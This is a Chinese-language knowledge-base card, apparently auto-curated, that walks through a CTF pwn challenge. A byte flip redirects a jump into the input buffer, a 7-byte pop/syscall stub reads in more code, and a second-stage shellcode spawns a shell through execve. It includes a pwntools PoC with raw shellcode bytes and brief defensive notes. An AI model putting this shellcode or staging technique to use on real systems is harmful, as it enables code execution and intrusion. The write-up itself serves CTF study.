---
id: ctf-pwn-jump-offset-flip-7byte-pop-read-bootstrap-execve
title: 翻转跳转偏移令控制流落入输入缓冲，仅 7 字节 pop 链（pop rax; pop rdx; pop rax; xor edi,edi; syscall）发起 read 读入二阶段 call-pop execve shellcode
type: scenario
domain: ctf
path: ctf/pwn
technique: jump-offset-flip-7byte-pop-chain-read-bootstrap-execve
tags:
- ctf/pwn
- shellcode
- 7-byte
- read
- staging
- pop-chain
- execve
- jump-offset
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1414
  verified_at: '2026-12-20T08:43:44+08:00'
  notes: 已对照原文题解与脚本核对：翻转跳转偏移 0xbc/byte-offset 3、反向链式 XOR 预编码 a*(0x2e-7)+code、7 字节 pop rax;pop rdx;pop rax;xor edi,edi;syscall、二阶段 a*45+sc 均与原文一致；已将 eb 0b 的跳转目标说明纠正为跳到偏移 13 的 call（原表述与字节布局不符）、sc 长度改 34 字节，并同步 staging；PoC 未复跑。
url: /docs/ctf/pwn/ctf-pwn-jump-offset-flip-7byte-pop-read-bootstrap-execve/
draft: false
kb_aliases:
- 7 字节 pop 链 read 自举
- pop rax pop rdx pop rax syscall
- 跳转偏移翻转 7 字节 shellcode
- 7 字节二阶段 shellcode
- read 自举 execve
---

## 一句话结论

题目允许翻转一个字节且对输入做从后往前的链式 XOR 解码；翻转跳转指令的偏移字节可让跳转落入输入缓冲，从而在入口处只能控 7 字节：`pop rax; pop rdx; pop rax; xor edi, edi; syscall`（`58 5a 58 31 ff 0f 05`）借用落地时的栈上值（`rdx` 长度、`rax=0`）并清 `rdi=0`，向已指向可写区的 `rsi` 发起 `read(0, rsi, rdx)` 读入二阶段（45 字节 `'a'` 填充 + call-pop `execve("/bin//bash", 0, 0)` shellcode），随后控制流转到刚读入的 shellcode。

## 原理

- **翻字节改写跳转**：远程题给一个翻转原语（选一个目标字节与字节内的偏移/位），把跳转指令的 rel32/rel8 偏移字节翻掉后，原本的跳转目标被改到输入缓冲之中。
- **输入解码层**：提交的输入会先经过一次反向链式 XOR 解码：`for i in range(len-2, -1, -1): s[i] = s[i+1] ^ s[i]`。因此发送前要用同一函数把期望的明文预编码（PoC 里 `decrypt('a'*(0x2e-7) + code)`），让解码后的输入尾部正好是 7 字节代码。
- **7 字节 read 自举**：`read` 需要 `rax=0`（SYS_read）、`rdi=0`（stdin）、`rsi` 可写缓冲、`rdx` 长度。落地处只有 7 字节：
  - `58` `pop rax`、`5a` `pop rdx`、`58` `pop rax`：依次从栈上弹出，给 `rax`/`rdx` 装入值（最后一个 `pop rax` 取到 0）；
  - `31 ff` `xor edi, edi`：清 `rdi=0`；
  - `0f 05` `syscall`：此时 `rsi` 已指向可写缓冲 → 执行 `read(0, rsi, rdx)`。
- **二阶段 call-pop execve**：随后发送 `b'a'*45 + sc`，其中 `sc` 是 34 字节的 `execve("/bin//bash")`：`eb 0b` 跳到偏移 13 的 `call`（跳过中间 `5f 48 31 d2 52 5e 6a 3b 58 0f 05` 一段）；`e8 f0 ff ff ff`（call rel32 = -16）把紧跟其后的 `"////bin////bash\0"`（偏移 18）地址压栈并向回 call 到偏移 2 的 `5f`（`pop rdi`），`pop rdi` 弹出该地址作为 rdi；随后顺次执行 `xor rdx,rdx; push rdx; pop rsi`（argv=NULL）；`push 0x3b; pop rax; syscall` 执行 `execve("/bin//bash", NULL, NULL)`。

## 触发条件

- 远程题提供单字节翻转原语，且入口由一条跳转指令控制，其偏移字节可被翻到输入缓冲（输入缓冲在跳转可达范围内）；
- 落地处栈上残留能被 `pop` 序列利用的值（能弹出 `rax=0` 与 `rdx` 长度），且 `rsi` 指向可写缓冲；
- 输入先经过已知可逆变换（此处反向链式 XOR），可按同函数预编码。

## 利用步骤

1. 逆出输入解码顺序（反向链式 XOR）与跳转偏移所在字节。
2. 用翻转原语改写跳转偏移（PoC：`0xbc` 与 byte-offset `3`），使跳转目标落到输入缓冲。
3. 第一段发送 `decrypt(b'a'*(0x2e-7) + code)`，`code = asm("pop rax; pop rdx; pop rax; xor edi, edi; syscall")`（解码后为 0x27 个 `'a'` + 7 字节代码，代码位于入口）。
4. 紧接发送二阶段 `b'a'*45 + sc`：`syscall` 把其读入 `rsi` 指向的缓冲区；按原文表述，随后控制流转到刚读入的 shellcode，执行 `execve("/bin//bash", NULL, NULL)` 拿 shell。

## PoC

```python
from pwn import *
context.arch = 'amd64'

sc = ("\xeb\x0b\x5f\x48\x31\xd2\x52\x5e\x6a\x3b\x58\x0f\x05"
      "\xe8\xf0\xff\xff\xff"
      "\x2f\x2f\x2f\x2f\x62\x69\x6e\x2f\x2f\x2f\x2f\x62\x61\x73\x68\x00")

def decrypt(s):                      # 与题目解码同构：反向链式 XOR
    a = list(map(ord, s))
    for i in range(len(a) - 2, -1, -1):
        a[i] = a[i+1] ^ a[i]
    return ''.join(map(chr, a))

io.recvuntil("want to flip"); io.sendline("0xbc")
io.recvuntil("byte-offset"); io.sendline("3")
io.recvuntil("win:")

code = asm("pop rax; pop rdx; pop rax; xor edi, edi; syscall")   # 7 字节
io.send(decrypt('a' * (0x2e - 7) + code))
time.sleep(0.5)
io.sendline('a' * 45 + sc)           # 二阶段：填充 + call-pop execve
io.interactive()
```

说明：PoC 按原文脚本整理；原文未展开 read 之后控制流跳到二阶段 shellcode 的具体指令（由题目原有流程决定）。

## 变体与关联

- [[ctf-pwn-shellcode-7byte-xchg-read-getdents-dir-bruteforce]]：同样是 7 字节一阶段 read 自举，但那条靠 `xchg rdi,rsi; mov dl,0x80; syscall` 利用入口寄存器初值；本卡用 `pop` 取栈上值并用 `xor edi,edi` 清 fd，入口由跳转偏移翻转限定。
- [[binary-pwn-sandbox-escape-register-reuse-reread-staging]]：0xb 字节 read(0, RWX, len) 复用入口寄存器载入二阶段。
- [[binary-pwn-sandbox-escape-tiny-shellcode-read-self-loop-staging]]：10 字节段读自身并 jmp 回跳。
- [[binary-pwn-sandbox-escape-minimal-shellcode-byte-budget-nul-free-scanf-badchar]]：极短 shellcode 预算表。
- 变体：栈上值不同可换 `xchg`/`mov dl,imm` 组合；二阶段可换 ORW；若翻转后跳转只能落到固定小段，需算准输入尾部 7 字节被解码后的落地位置。

## 检测与防御

- **出题/防护**：禁止翻转落到跳转指令或偏移字节（可翻转位置白名单）；在跳转入口前清空寄存器/栈；输入缓冲页设 NX；解码前检查跳转目标在合法代码段内。
- **分析**：看到单字节翻转原语→计算被改写的 rel 偏移；落地仅 7 字节时只可能是数个字节的 syscall 自举（`read`/`mmap` 等），紧跟读入缓冲的下一次输入即可。
- **边界**：原题未给出落地时寄存器/栈初值细节，利用依赖这些值恰好满足 `pop` 序列；不同环境需重新核对。
